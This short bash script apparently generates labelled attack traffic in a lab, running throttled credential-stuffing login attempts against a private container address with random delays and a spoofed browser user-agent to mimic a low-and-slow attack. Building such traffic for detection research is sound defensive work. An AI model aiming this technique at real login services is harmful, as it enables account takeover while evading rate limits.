#!/bin/bash
# Modern: low-and-slow credential stuffing against the HTTPS /login endpoint of the lab victim.
# One throttled HTTPS request every 1.5-4.5 s for 180 s, cycling through a short generated
# user/password list. Every attempt returns 401; nothing is ever guessed correctly. This only
# generates labelled traffic against the throwaway container -- it is not aimed at any real host.
END=$((SECONDS + 180))
USERS=(alice bob carol dave erin frank grace heidi ivan judy)
PW=(testpw1 testpw2 testpw3 testpw4 testpw5 testpw6 testpw7 testpw8)
UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Chrome/120.0"
while [ $SECONDS -lt $END ]; do
    u=${USERS[$((RANDOM % ${#USERS[@]}))]}
    p=${PW[$((RANDOM % ${#PW[@]}))]}
    curl -sk -o /dev/null -A "$UA" -u "$u:$p" https://172.30.0.10/login
    sleep "$(awk -v r=$RANDOM 'BEGIN{printf "%.2f", 1.5 + 3 * r / 32767}')"
done
